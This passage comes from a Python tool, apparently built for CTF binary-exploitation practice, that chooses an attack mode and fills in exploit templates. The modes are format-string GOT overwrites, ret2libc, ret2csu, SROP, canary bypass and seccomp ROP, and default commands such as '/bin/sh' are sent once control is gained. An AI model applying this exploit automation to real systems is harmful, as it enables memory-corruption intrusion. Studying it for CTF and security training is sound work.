                                       "pie-partial", "pie-leak-fmt", "fmt-leak-win",
                                       "strlen-append", "fmtstr", "fmt-write",
                                       "fmt-two-stage", "fmt-menu", "fmt-bytewise",
                                       "fmt-one-shot", "fmt-login", "canary-fmt",
                                       "canary-s-pie", "canary-got", "fork-canary",
                                       "canary-ret2libc", "fmt-libc32", "seccomp-orw"],
                    default="auto")
    ap.add_argument("--fmt-got-sym", default="printf", help="fmt-libc32: 用来泄漏的 GOT")
    ap.add_argument("--fmt-write-got", default="strlen",
                    help="fmt-libc32: 要改写的 GOT（默认 strlen，避免提示符被 system 接管）")
    ap.add_argument("--fmt-target-sym", default="system", help="fmt-libc32: 写入的函数")
    ap.add_argument("--fmt-leak-idx", type=int, default=9)
    ap.add_argument("--fmt-leak-pad", type=int, default=5)
    ap.add_argument("--fmt-prefix", type=int, default=9, help="输出前缀长度，如 Repeater:")
    ap.add_argument("--fmt-base", type=int, default=0,
                    help="fmt-libc32: 非 0 时直接用 fmtstr_payload(该参数下标, ...)")
    ap.add_argument("--fmt-prompt", default="Please tell me:")
    ap.add_argument("--fmt-cmd", default="id; echo __PWNED__",
                    help="fmt-libc32: 起 shell 后执行的命令（alarm 题不能交互）")
    ap.add_argument("--gift-prompt", default="help u!\n",
                    help="canary-ret2libc: 泄漏输入前的提示（建议带换行）")
    ap.add_argument("--vuln-prompt", default="story!\n",
                    help="canary-ret2libc: 溢出输入前的提示（建议带换行）")
    ap.add_argument("--bss", default="", help="seccomp-orw / ret2csu: 可写地址")
    ap.add_argument("--pre-wait", action="append", default=[],
                    help="ret2libc: 发 payload 前先 recvuntil 的标记（可重复，与 --pre-send 配对）")
    ap.add_argument("--pre-send", action="append", default=[],
                    help="ret2libc: 发 payload 前先 send 的字节（可重复，支持 \\n/\\xNN）")
    ap.add_argument("--pie-base", default="",
                    help="seccomp-orw: PIE 运行时基址（关 ASLR 时由 gdb 读出）")
    ap.add_argument("--read-sym", default="read", help="ret2csu: 读函数符号")
    ap.add_argument("--system-sym", default="system", help="ret2csu: 目标函数符号")
    ap.add_argument("--read-len", type=lambda x: int(x, 0), default=0x100,
                    help="ret2csu: 第二次 read 的长度")
    ap.add_argument("--pop-rax", default="",
                    help="srop: pop rax; syscall 的地址（不给则搜索）")
    ap.add_argument("--syscall", default="",
                    help="srop: syscall 地址（默认 POP_RAX+1）")
    ap.add_argument("--srop-data", default="",
                    help="srop: 第二阶段写入的固定地址（默认 elf.bss()）")
    ap.add_argument("--stage2-offset", type=lambda x: int(x, 0), default=0x200,
                    help="srop: 伪栈 / 第二阶段偏移")
    ap.add_argument("--srop-read-len", type=lambda x: int(x, 0), default=0x400,
                    help="srop: 第二阶段 read 长度")
    ap.add_argument("--no-one-gadget", action="store_true",
                    help="ret2libc: 不生成 one_gadget 回退候选")
    ap.add_argument("--orw-path", default="/flag", help="seccomp-orw: 要读取的文件")
    ap.add_argument("--max-input", type=lambda x: int(x, 0), default=0,
                    help="seccomp-orw: 漏洞 read 的长度上限；payload 超限时明确报错")
    ap.add_argument("--got-sym", default="__stack_chk_fail", help="canary-got: 要改写的 GOT")
    ap.add_argument("--fmt-idx", type=int, default=None,
                    help="格式串参数位置；canary-got 默认 7，pie-leak-fmt 默认自动")
    ap.add_argument("--leak-count", type=int, default=48,
                    help="pie-leak-fmt: 连续发送多少个 %%p")
    ap.add_argument("--pie-offset", default="",
                    help="pie-leak-fmt: 泄漏返回地址的静态偏移（不给则用 call 下一条地址候选）")
    ap.add_argument("--target-got", default="printf",
                    help="pie-leak-fmt: 要改写的 GOT（默认 printf）")
    ap.add_argument("--target-sym", default="",
                    help="pie-leak-fmt: 写入的函数（默认 system；没有则用 win 符号）")
    ap.add_argument("--cmd", default="id; echo __PWNED__",
                    help="pie-leak-fmt: GOT 改写后发送的命令")
    ap.add_argument("--prompt", default="",
                    help="pie-leak-fmt: 每次输入前的提示（可留空）")
    ap.add_argument("--win-idx", type=int, default=0,
                    help="fmt-leak-win: 泄漏 win 的 %%N$p 下标")
    ap.add_argument("--guard-idx", type=int, default=0,
                    help="fmt-leak-win: 泄漏 guard 的 %%N$p 下标（0=没有 guard）")
    ap.add_argument("--guard-offset", type=lambda x: int(x, 0), default=0,
                    help="fmt-leak-win: buf 到 guard 槽的偏移")
    ap.add_argument("--length-prompt", default="",
                    help="fmt-leak-win: 输入 payload 长度前的提示")
    ap.add_argument("--payload-prompt", default="",
                    help="fmt-leak-win: 输入 payload 前的提示")
    ap.add_argument("--menu-first", type=int, default=-1,
                    help="strlen-append: 第一次 read 前的菜单数字")
    ap.add_argument("--menu-second", type=int, default=-1,
                    help="strlen-append: 第二次 read 前的菜单数字")
    ap.add_argument("--menu-exit", type=int, default=-1,
                    help="strlen-append: 退出循环的菜单数字")
    ap.add_argument("--first-len", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 第一次 read 的长度")
    ap.add_argument("--saved-rip-offset", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: buf 到 saved RIP 的偏移")
    ap.add_argument("--target-addr", default="",
                    help="strlen-append: 目标地址（如 0x40072b）")
    ap.add_argument("--target-offset", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 配合 --symbol，目标=符号+偏移")
    ap.add_argument("--first-prompt", default="",
                    help="strlen-append: 第一次 read 前的提示")
    ap.add_argument("--second-prompt", default="",
                    help="strlen-append: 第二次 read 前的提示")
    ap.add_argument("--pad", type=lambda x: int(x, 0), default=-1,
                    help="strlen-append: 直接指定 padding（-1=自动试）")
    ap.add_argument("--strlen", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 已知 strlen 时，pad=saved_rip-strlen")
    ap.add_argument("--no-final-null", action="store_true",
                    help="strlen-append: 退出后不补发 \\x00（默认补发）")
    ap.add_argument("--write-size", default="byte",
                    help="fmtstr/fmt-write: fmtstr_payload 的 write_size（byte/short/int/long）")
    ap.add_argument("--numbwritten", type=int, default=0,
                    help="fmtstr/fmt-write: fmtstr_payload 的 numbwritten")
    ap.add_argument("--write-addr", type=lambda x: int(x, 0), default=None,
                    help="fmt-write: 要写入的地址")
    ap.add_argument("--write-value", type=lambda x: int(x, 0), default=None,
                    help="fmt-write: 要写入的值")
    ap.add_argument("--write-offset", type=int, default=None,
                    help="fmt-write: 格式串起始对应的参数下标")
    ap.add_argument("--fmt-offset", type=int, default=0,
                    help="fmt-two-stage: 格式串起始对应的参数下标")
    ap.add_argument("--first-got", default="puts",
                    help="fmt-two-stage: 第一轮 GOT 名")
    ap.add_argument("--first-sym", default="main",
                    help="fmt-two-stage: 第一轮目标符号")
    ap.add_argument("--second-got", default="printf",
                    help="fmt-two-stage: 第二轮 GOT 名")
    ap.add_argument("--second-sym", default="system",
                    help="fmt-two-stage: 第二轮目标符号")
    ap.add_argument("--menu-prompt", default="3) Exit",
                    help="fmt-menu: 菜单提示")
    ap.add_argument("--menu-choose", default="1",
                    help="fmt-menu: 选择输入的菜单数字")
    ap.add_argument("--menu-trigger", default="2",
                    help="fmt-menu: 触发输出的菜单数字")
    ap.add_argument("--input-prompt", default="\n",
                    help="fmt-menu: 选择 1 后、输入前的提示")
    ap.add_argument("--leak-fmt", default="",
                    help="fmt-menu: 泄漏格式串，如 %%2$p")
    ap.add_argument("--leak-sym", default="puts",
                    help="fmt-menu: 泄漏对应的 libc 符号")
    ap.add_argument("--leak-adjust", type=lambda x: int(x, 0), default=0,
                    help="fmt-menu: leak - adjust - libc.sym[leak_sym]")
    ap.add_argument("--shell-input", default="/bin/sh",
                    help="fmt-menu: GOT 改写后发送的触发字符串")
    ap.add_argument("--libc-sym", default="__libc_start_main",
                    help="fmt-bytewise: 泄漏对应的 libc 符号")
    ap.add_argument("--libc-adjust", type=lambda x: int(x, 0), default=247,
                    help="fmt-bytewise: leak - adjust - libc.sym[libc_sym]")
    ap.add_argument("--stack-adjust", type=lambda x: int(x, 0), default=0x10,
                    help="fmt-bytewise: rbp = stack_leak - adjust")
    ap.add_argument("--ptr-idx1", type=int, default=6,
                    help="fmt-bytewise: 写 rbp±4 的 %%N$hn 下标")
    ap.add_argument("--ptr-idx2", type=int, default=10,
                    help="fmt-bytewise: 写 GOT±2 的 %%N$hn 下标")
    ap.add_argument("--half-base", type=int, default=5,
                    help="fmt-bytewise: 写 system 两半的起始参数下标")
    ap.add_argument("--marker", default="qwq",
                    help="fmt-bytewise: 每轮 payload 末尾的同步标记")
    ap.add_argument("--fmt-token1", default="%28c%10$hhn",
                    help="fmt-one-shot: 第一个 printf token")
    ap.add_argument("--fmt-token2", default="%34219c%18$hn",
                    help="fmt-one-shot: 第二个 printf token")
    ap.add_argument("--separator", default="|",
                    help="fmt-one-shot: 两个 token 的分隔符")
    ap.add_argument("--tries", type=int, default=1,
                    help="fmt-one-shot: 重试次数")
    ap.add_argument("--name-prompt", default="Please input your name: \n",
                    help="fmt-login: 用户名提示")
    ap.add_argument("--pass-prompt", default="Please input your password: \n",
                    help="fmt-login: 密码提示")
    ap.add_argument("--again-prompt", default="Try again!\n",
                    help="fmt-login: 错误密码后的再次输入提示")
    ap.add_argument("--leak-prefix", default="aaaa",
                    help="fmt-login: 泄漏输出前缀")
    ap.add_argument("--stack-fmt", default="aaaa%6$p",
                    help="fmt-login: 泄漏 rbp 的格式串")
    ap.add_argument("--byte-base", type=int, default=7,
                    help="fmt-login: 最终三字节写入的起始参数下标")
    ap.add_argument("--login-adjust", type=lambda x: int(x, 0), default=241,
                    help="fmt-login: leak - adjust - libc.sym[libc_sym]（默认 241）")
    ap.add_argument("--junk-words", type=int, default=3, help="fork-canary: canary 后的填充字数")
    ap.add_argument("--canary-bytes", type=int, default=3, help="fork-canary: 泄漏的 canary 字节数")
    ap.add_argument("--loader", default="", help="32 位题用 ld-linux.so.2 路径")
    ap.add_argument("--libdir", default="", help="--loader 的 --library-path")
    ap.add_argument("--leak-idx", type=int, default=0, help="canary-fmt: %%N$p 的 N")
    ap.add_argument("--target-byte", default="0x3f",
                    help="canary-s-pie: 1 字节部分覆写的目标低字节")
    ap.add_argument("--leak-prompt", default="Input your Name:")
    ap.add_argument("--echo-prompt", default="Hello ")
    ap.add_argument("--success", default="", help="canary-fmt: 非 shell 题的成功字符串")
    ap.add_argument("--out")
    ap.add_argument("--run", action="store_true")
    args = ap.parse_args()

    elf = ELF(args.binary, checksec=False)
    recon(elf, args.binary)
    if args.libc_ver:
        args.libc = resolve_libc_ver(args.libc_ver, elf.bits)

    padding = args.padding
    if padding is None and args.auto_pad and args.mode not in ("fmtstr", "fmt-libc32", "pie-leak-fmt", "strlen-append", "fmt-write", "fmt-two-stage", "fmt-menu", "fmt-bytewise", "fmt-one-shot", "fmt-login"):
        padding = detect_padding(args.binary, elf)
        if padding is None:
            sys.exit("[-] 自动探测 padding 失败，请加 --padding N")
    if args.mode not in ("fmtstr", "fmt-libc32", "pie-leak-fmt", "strlen-append", "fmt-write", "fmt-two-stage", "fmt-menu", "fmt-bytewise", "fmt-one-shot", "fmt-login") and padding is None:
        sys.exit("[-] 需要 --padding N 或 --auto-pad")
    stage(2, "offset", f"padding={padding} (source={'auto-pad' if args.auto_pad else 'cli'})")

    symbol, sym_off = find_target(elf, args.symbol)
    mode = args.mode
    if mode == "auto":
        if elf.pie and elf.canary and "printf" in (elf.plt or {}):
            mode = "canary-s-pie"
        elif elf.canary and symbol and "printf" in (elf.plt or {}):
            mode = "canary-fmt"
        elif (elf.bits == 32 and args.libc and "printf" in (elf.got or {})
              and "system" not in (elf.plt or {})):
            mode = "fmt-libc32"
        elif elf.pie and "printf" in (elf.plt or {}) and not symbol:
            mode = "pie-leak-fmt"
        elif args.libc:
            mode = "ret2libc"
        elif (not elf.pie and not symbol and "read" in (elf.got or {})
              and "system" in (elf.got or {}) and all(find_csu(elf))):
            mode = "ret2csu"
        elif elf.pie:
            mode = "pie-partial" if symbol else "ret2win"
        else:
            mode = "ret2win" if symbol else "ret2libc"
    if mode == "canary-s-pie":
        stage(3, "address", f"mode=canary-s-pie target_byte={args.target_byte} "
                            f"(1 字节部分覆写，无需基址)")
    elif mode == "pie-leak-fmt":
        stage(3, "address", "mode=pie-leak-fmt (%N$p 泄漏 PIE base → GOT 覆写)")
    elif mode == "fmt-leak-win":
        stage(3, "address", f"mode=fmt-leak-win win_idx={args.win_idx} "
                            f"guard_idx={args.guard_idx or '-'}")
    elif mode == "strlen-append":
        stage(3, "address", f"mode=strlen-append menu={args.menu_first}/"
                            f"{args.menu_second}/{args.menu_exit} "
                            f"saved_rip_off={hex(args.saved_rip_offset)}")
    elif mode == "fmt-write":
        stage(3, "address", f"mode=fmt-write addr={hex(args.write_addr or 0)} "
                            f"value={hex(args.write_value or 0)} "
                            f"offset={args.write_offset}")
    elif mode == "fmt-two-stage":
        stage(3, "address", f"mode=fmt-two-stage offset={args.fmt_offset} "
                            f"{args.first_got}->{args.first_sym}, "
                            f"{args.second_got}->{args.second_sym}")
    elif mode == "fmt-menu":
        stage(3, "address", f"mode=fmt-menu leak={args.leak_fmt or '-'} "
                            f"target={args.target_got}->{args.target_sym or 'system'} "
                            f"offset={args.fmt_offset}")
    elif mode == "fmt-bytewise":
        stage(3, "address", f"mode=fmt-bytewise leak={args.leak_fmt or '%15$p,,,%6$p'} "
                            f"target={args.target_got}->{args.target_sym or 'system'}")
    elif mode == "fmt-one-shot":
        stage(3, "address", f"mode=fmt-one-shot token1={args.fmt_token1!r} "
                            f"token2={args.fmt_token2!r}")
    elif mode == "fmt-login":
        stage(3, "address", f"mode=fmt-login leak={args.leak_fmt or 'aaaa%15$p'} "
                            f"target={args.target_got}->{args.target_sym or 'system'}")
    elif mode == "srop":
        stage(3, "address", f"mode=srop pop_rax={args.pop_rax or 'auto'} "
                            f"syscall={args.syscall or 'auto'} data={args.srop_data or 'bss'}")
    elif mode == "seccomp-orw":
        stage(3, "address", "mode=seccomp-orw (open/read/write ROP，无 shell)")
    else:
        stage(3, "address", f"mode={mode} symbol={symbol or '-'} "
                            f"target={hex(elf.sym[symbol] + sym_off) if symbol else '-'}")
    if mode == "pie-partial" and "gets" in (elf.plt or {}):
        print("[!] 该二进制用 gets：gets 会补 \\x00，破坏返回地址第 3 字节，"
              "部分覆写不可靠；建议改用 read 型输入或先泄漏基址")

    title = os.path.basename(args.binary)
    common = dict(title=title, arch="amd64" if elf.bits == 64 else "i386",
                  binary_rel=os.path.basename(args.binary), padding=padding, align=1,
                  pre_wait=args.pre_wait, pre_send=args.pre_send,
                  win_off=0, pie_base=int(args.pie_base, 0) if args.pie_base else 0)
    out = args.out or (os.path.basename(args.binary) + ".exp.py")

    if mode == "ret2win":
        if not symbol and not args.target_addr:
            sys.exit("[-] 没找到 win/backdoor 类符号，试试 --symbol 或 --target-addr")
        code = RET2WIN_TEMPLATE.format(
            symbol=symbol or "-", sym_offset=sym_off,
            target_addr=args.target_addr or 0,
            success=args.success, **common
        )
    elif mode == "srop":
        if args.pop_rax:
            pop_rax = int(args.pop_rax, 0)
        else:
            # 语义搜索（按 ELF 架构找 gadget）：不要用 asm() 拼字节，
            # 它走全局默认 context（i386），在 amd64 目标上永远搜不到（P1-1）
            try:
                g = ROP(elf).find_gadget(["pop rax", "syscall", "ret"])
            except Exception:
                g = None
            if not g:
                sys.exit("[-] 没找到 pop rax; syscall; ret，请用 --pop-rax/--syscall")
            pop_rax = g.address
        syscall = int(args.syscall, 0) if args.syscall else pop_rax + 1
        data = int(args.srop_data, 0) if args.srop_data else elf.bss()
        print(f"[*] srop: pop_rax={pop_rax:#x} syscall={syscall:#x} data={data:#x}")
        code = SROP_TEMPLATE.format(
            pop_rax=hex(pop_rax), syscall=hex(syscall), data=hex(data),
            stage2_off=hex(args.stage2_offset), read_len=hex(args.srop_read_len),
            cmd=args.cmd, success=args.success, **common
        )
    elif mode == "ret2csu":
        if elf.bits != 64:
            sys.exit("[-] ret2csu 目前只支持 amd64")
        if elf.pie:
            sys.exit("[-] ret2csu 目前要求非 PIE（PIE 需要先泄漏基址）")
        if args.read_sym not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.read_sym}")
        if args.system_sym not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.system_sym}")
        pop_csu, call_csu = find_csu(elf)
        if not pop_csu or not call_csu:
            sys.exit("[-] 没找到 __libc_csu_init 的 pop/call 段")
        bss = int(args.bss, 0) if args.bss else elf.bss()
        print(f"[*] csu: pop={pop_csu:#x} call={call_csu:#x} "
              f"read_got={elf.got[args.read_sym]:#x} "
              f"system_got={elf.got[args.system_sym]:#x} bss={bss:#x}")
        code = RET2CSU_TEMPLATE.format(
            pop_csu=hex(pop_csu), call_csu=hex(call_csu),
            read_got=hex(elf.got[args.read_sym]),
            system_got=hex(elf.got[args.system_sym]),
            bss=hex(bss), read_len=hex(args.read_len),
            cmd=args.cmd, success=args.success, **common
        )
    elif mode == "pie-partial":
        if symbol:
            win_off = elf.sym[symbol]
        elif args.target_offset:
            win_off = args.target_offset
        else:
            sys.exit("[-] PIE 部分覆写需要 --symbol 或 --target-offset（目标函数静态偏移）")
        common = dict(common, win_off=win_off)
        code = PIEPARTIAL_TEMPLATE.format(symbol=symbol or "-", delta=0, **common)
    elif mode == "pie-leak-fmt":
        if not elf.pie:
            sys.exit("[-] pie-leak-fmt 只用于 PIE；非 PIE 请用 --mode fmtstr")
        if elf.relro == "Full":
            sys.exit("[-] Full RELRO：GOT 只读，pie-leak-fmt 需要 Partial/No RELRO")
        if "printf" not in (elf.got or {}):
            sys.exit("[-] 没有 printf GOT，无法做 fmt 覆写")
        target_sym = args.target_sym
        if not target_sym:
            if "system" in (elf.plt or {}) or "system" in elf.symbols:
                target_sym = "system"
            elif symbol:
                target_sym = symbol
        if not target_sym:
            sys.exit("[-] 没找到 system/win 作为写入目标；用 --target-sym 指定")
        if target_sym not in elf.plt and target_sym not in elf.symbols:
            sys.exit(f"[-] 符号 {target_sym} 不存在")
        if args.target_got not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.target_got}；用 --target-got 指定")
        if args.pie_offset:
            offsets = [int(args.pie_offset, 0)]
        else:
            offsets = call_return_offsets(elf)
        if not offsets:
            sys.exit("[-] 没找到 call 返回地址候选；用 --pie-offset 指定泄漏偏移")
        print(f"[*] pie-leak-fmt: leak_offsets={len(offsets)} 个候选，"
              f"target={args.target_got}→{target_sym}")
        code = PIE_LEAK_FMT_TEMPLATE.format(
            leak_count=args.leak_count, leak_offsets=offsets[:400],
            leak_idx=args.leak_idx or 0, fmt_idx=args.fmt_idx or 0,
            target_got=args.target_got, target_sym=target_sym,
            cmd=args.cmd, prompt=args.prompt, success=args.success, **common
        )
    elif mode == "fmt-leak-win":
        if not symbol:
            sys.exit("[-] fmt-leak-win 需要 win/backdoor 符号（--symbol）")
        if not args.win_idx:
            sys.exit("[-] fmt-leak-win 需要 --win-idx N（泄漏 win 的 %N$p 下标）")
        if args.guard_idx and not args.guard_offset:
            sys.exit("[-] 有 --guard-idx 时必须给 --guard-offset")
        if padding is None:
            sys.exit("[-] fmt-leak-win 需要 --padding（buf 到 saved RIP）")
        code = FMT_LEAK_WIN_TEMPLATE.format(
            win_sym=symbol, win_idx=args.win_idx, guard_idx=args.guard_idx,
            guard_offset=args.guard_offset, leak_prompt=args.leak_prompt,
            length_prompt=args.length_prompt, payload_prompt=args.payload_prompt,
            success=args.success, **common
        )
    elif mode == "strlen-append":
        if args.menu_first < 0 or args.menu_second < 0 or args.menu_exit < 0:
            sys.exit("[-] strlen-append 需要 --menu-first/--menu-second/--menu-exit")
        if not args.first_len or not args.saved_rip_offset:
            sys.exit("[-] strlen-append 需要 --first-len 和 --saved-rip-offset")
        if args.target_addr:
            target = int(args.target_addr, 0)
        else:
            if not symbol:
                sys.exit("[-] strlen-append 需要 --target-addr 或 --symbol")
            target = elf.sym[symbol] + args.target_offset
        code = STRLEN_APPEND_TEMPLATE.format(
            first_choice=args.menu_first, second_choice=args.menu_second,
            exit_choice=args.menu_exit, first_len=args.first_len,
            saved_rip_off=args.saved_rip_offset, target=target,
            prompt1=args.first_prompt, prompt2=args.second_prompt,
            pad=args.pad, strlen=args.strlen,
            final_null=not args.no_final_null,
            cmd=args.cmd, success=args.success, **common
        )
    elif mode == "canary-s-pie":
        code = CANARY_SPIE_TEMPLATE.format(
            target_byte=args.target_byte, leak_prompt=args.leak_prompt,
            echo_prompt=args.echo_prompt, success=args.success, **common
        )
    elif mode == "canary-got":
        if not symbol:
            sys.exit("[-] canary-got 需要目标函数符号（--symbol get_flag）")
        code = CANARY_GOT_TEMPLATE.format(
            symbol=symbol, got_sym=args.got_sym, fmt_idx=args.fmt_idx or 7,
            cmd=args.cmd, success=args.success,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "seccomp-orw":
        if elf.bits != 64:
            sys.exit("[-] seccomp-orw 目前只支持 64 位")
        pie_base = int(args.pie_base, 0) if args.pie_base else 0
        if elf.pie and not pie_base:
            sys.exit("[-] PIE：请用 --pie-base 指定运行时基址（或先泄漏后再手工拼 ORW）")
        bss = int(args.bss, 0) if args.bss else elf.bss()
        try:
            rop = ROP(elf)
            need = {
                "pop rax": rop.find_gadget(["pop rax", "ret"]),
                "pop rdi": rop.find_gadget(["pop rdi", "ret"]),
                "pop rsi": rop.find_gadget(["pop rsi", "ret"]),
                "pop rdx": rop.find_gadget(["pop rdx", "ret"]),
                "syscall": (rop.find_gadget(["syscall", "ret"])
                            or rop.find_gadget(["syscall"])),
            }
        except Exception as e:
            sys.exit(f"[-] gadget 搜索失败: {e}")
        miss = [k for k, v in need.items() if not v]
        if miss:
            sys.exit(f"[-] 缺少 gadget {miss}，无法自动 ORW")
        code = ORW64_TEMPLATE.format(
            bss=hex(bss), orw_path=args.orw_path, max_input=args.max_input,
            success=args.success,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fmt-libc32":
        if elf.bits != 32:
            sys.exit("[-] fmt-libc32 只支持 32 位")
        if not args.libc or args.libc == "auto":
            sys.exit("[-] fmt-libc32 需要明确 --libc")
        code = FMT_LIBC32_TEMPLATE.format(
            libc_rel=os.path.abspath(args.libc),
            got_sym=args.fmt_got_sym, write_got_sym=args.fmt_write_got,
            target_sym=args.fmt_target_sym,
            fmt_leak_idx=args.fmt_leak_idx, fmt_leak_pad=args.fmt_leak_pad,
            fmt_prefix=args.fmt_prefix, fmt_prompt=args.fmt_prompt,
            fmt_cmd=args.fmt_cmd, fmt_base=args.fmt_base,
            write_size=args.write_size, numbwritten=args.numbwritten,
            success=args.success, loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "canary-ret2libc":
        if not args.libc or args.libc == "auto":
            sys.exit("[-] canary-ret2libc 需要明确 --libc（自动匹配暂未接入此模式）")
        if "main" not in elf.symbols:
            sys.exit("[-] 找不到 main 符号")
        try:
            if not ROP(elf).find_gadget(["pop rdi", "ret"]):
                sys.exit("[-] 缺少 pop rdi; ret")
        except Exception:
            sys.exit("[-] gadget 搜索失败")
        code = CANARY_RET2LIBC_TEMPLATE.format(
            libc_rel=os.path.abspath(args.libc), main="main",
            leak_idx=args.leak_idx, gift_prompt=args.gift_prompt,
            vuln_prompt=args.vuln_prompt, success=args.success,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fork-canary":
        if not symbol:
            sys.exit("[-] fork-canary 需要目标函数符号（--symbol backdoor）")
        code = FORK_CANARY_TEMPLATE.format(
            symbol=symbol, canary_bytes=args.canary_bytes, junk_words=args.junk_words,
            success=args.success, loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "canary-fmt":
        if not symbol:
            sys.exit("[-] canary-fmt 需要目标函数符号（--symbol）")
        code = CANARY_FMT_TEMPLATE.format(
            symbol=symbol, success=args.success, leak_idx=args.leak_idx, **common
        )
    elif mode == "fmt-login":
        if elf.pie:
            sys.exit("[-] fmt-login 目前只支持非 PIE")
        if not args.libc or args.libc == "auto":
            sys.exit("[-] fmt-login 需要明确 --libc")
        if args.target_got not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.target_got}")
        target_sym = args.target_sym or "system"
        libc = ELF(os.path.abspath(args.libc), checksec=False)
        if args.libc_sym not in libc.symbols:
            sys.exit(f"[-] libc 里没有 {args.libc_sym}")
        if target_sym not in libc.symbols:
            sys.exit(f"[-] libc 里没有 {target_sym}")
        leak_fmt = args.leak_fmt or "aaaa%15$p"
        code = FMT_LOGIN_TEMPLATE.format(
            name_prompt=args.name_prompt, pass_prompt=args.pass_prompt,
            again_prompt=args.again_prompt, leak_prefix=args.leak_prefix,
            leak_fmt=leak_fmt, stack_fmt=args.stack_fmt,
            libc_sym=args.libc_sym, libc_adjust=args.login_adjust,
            stack_adjust=args.stack_adjust, libc_path=os.path.abspath(args.libc),
            target_got=args.target_got, target_sym=target_sym,
            ptr_idx1=args.ptr_idx1, ptr_idx2=args.ptr_idx2,
            byte_base=args.byte_base, shell_input=args.shell_input,
            cmd=args.cmd, success=args.success,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fmt-one-shot":
        code = FMT_ONE_SHOT_TEMPLATE.format(
            token1=args.fmt_token1, token2=args.fmt_token2,
            sep=args.separator, prompt=args.prompt, cmd=args.cmd,
            success=args.success, tries=args.tries,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fmt-bytewise":
        if elf.pie:
            sys.exit("[-] fmt-bytewise 目前只支持非 PIE")
        if not args.libc or args.libc == "auto":
            sys.exit("[-] fmt-bytewise 需要明确 --libc")
        if args.target_got not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.target_got}")
        target_sym = args.target_sym or "system"
        libc = ELF(os.path.abspath(args.libc), checksec=False)
        if args.libc_sym not in libc.symbols:
            sys.exit(f"[-] libc 里没有 {args.libc_sym}")
        if target_sym not in libc.symbols:
            sys.exit(f"[-] libc 里没有 {target_sym}")
        leak_fmt = args.leak_fmt or "%15$p,,,%6$p"
        code = FMT_BYTEWISE_TEMPLATE.format(
            leak_fmt=leak_fmt, libc_sym=args.libc_sym,
            libc_adjust=args.libc_adjust, stack_adjust=args.stack_adjust,
            libc_path=os.path.abspath(args.libc), target_got=args.target_got,
            target_sym=target_sym, ptr_idx1=args.ptr_idx1, ptr_idx2=args.ptr_idx2,
            half_base=args.half_base, marker=args.marker,
            shell_input=args.shell_input, cmd=args.cmd, success=args.success,
            prompt=args.prompt, loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fmt-menu":
        if elf.pie:
            sys.exit("[-] fmt-menu 目前只支持非 PIE")
        if not args.libc or args.libc == "auto":
            sys.exit("[-] fmt-menu 需要明确 --libc")
        if not args.leak_fmt:
            sys.exit("[-] fmt-menu 需要 --leak-fmt（如 %2$p）")
        if not args.fmt_offset:
            sys.exit("[-] fmt-menu 需要 --fmt-offset N")
        if args.target_got not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.target_got}")
        target_sym = args.target_sym or "system"
        libc = ELF(os.path.abspath(args.libc), checksec=False)
        if args.leak_sym not in libc.symbols:
            sys.exit(f"[-] libc 里没有 {args.leak_sym}")
        if target_sym not in libc.symbols:
            sys.exit(f"[-] libc 里没有 {target_sym}")
        if args.write_size not in ("byte", "short", "int", "long"):
            sys.exit("[-] --write-size 只支持 byte/short/int/long")
        code = FMT_MENU_TEMPLATE.format(
            menu_prompt=args.menu_prompt, menu_choose=args.menu_choose,
            menu_trigger=args.menu_trigger, input_prompt=args.input_prompt,
            fmt_offset=args.fmt_offset, leak_fmt=args.leak_fmt,
            leak_sym=args.leak_sym, leak_adjust=args.leak_adjust,
            libc_path=os.path.abspath(args.libc), target_got=args.target_got,
            target_sym=target_sym, shell_input=args.shell_input,
            write_size=args.write_size, numbwritten=args.numbwritten,
            cmd=args.cmd, success=args.success,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fmt-two-stage":
        if elf.pie:
            sys.exit("[-] fmt-two-stage 目前只支持非 PIE")
        if not args.fmt_offset:
            sys.exit("[-] fmt-two-stage 需要 --fmt-offset N")
        if args.first_got not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.first_got}")
        if args.second_got not in (elf.got or {}):
            sys.exit(f"[-] GOT 里没有 {args.second_got}")
        if args.first_sym not in elf.symbols and args.first_sym not in (elf.plt or {}):
            sys.exit(f"[-] 符号 {args.first_sym} 不存在")
        if args.second_sym not in elf.symbols and args.second_sym not in (elf.plt or {}):
            sys.exit(f"[-] 符号 {args.second_sym} 不存在")
        if args.write_size not in ("byte", "short", "int", "long"):
            sys.exit("[-] --write-size 只支持 byte/short/int/long")
        code = FMT_TWO_STAGE_TEMPLATE.format(
            fmt_offset=args.fmt_offset,
            first_got=args.first_got, first_sym=args.first_sym,
            second_got=args.second_got, second_sym=args.second_sym,
            write_size=args.write_size, numbwritten=args.numbwritten,
            prompt=args.prompt, cmd=args.cmd, success=args.success,
            loader=args.loader, libdir=args.libdir, **common
        )
    elif mode == "fmt-write":
        if args.write_addr is None or args.write_value is None or args.write_offset is None:
            sys.exit("[-] fmt-write 需要 --write-addr/--write-value/--write-offset")
        if args.write_size not in ("byte", "short", "int", "long"):
            sys.exit("[-] --write-size 只支持 byte/short/int/long")
        code = FMT_WRITE_TEMPLATE.format(
            write_addr=hex(args.write_addr), write_value=hex(args.write_value),
            fmt_offset=args.write_offset, write_size=args.write_size,
            numbwritten=args.numbwritten, prompt=args.prompt, cmd=args.cmd,
            success=args.success, loader=args.loader, libdir=args.libdir,
            **common
        )
    elif mode == "fmtstr":
        if elf.pie:
            sys.exit("[-] 当前 fmtstr 模板只支持非 PIE（GOT 需要基址）")
        if "printf" not in elf.got:
            sys.exit("[-] 没有 printf GOT，无法做格式化字符串 GOT 覆写")
        if "system" not in elf.plt and "system" not in elf.symbols:
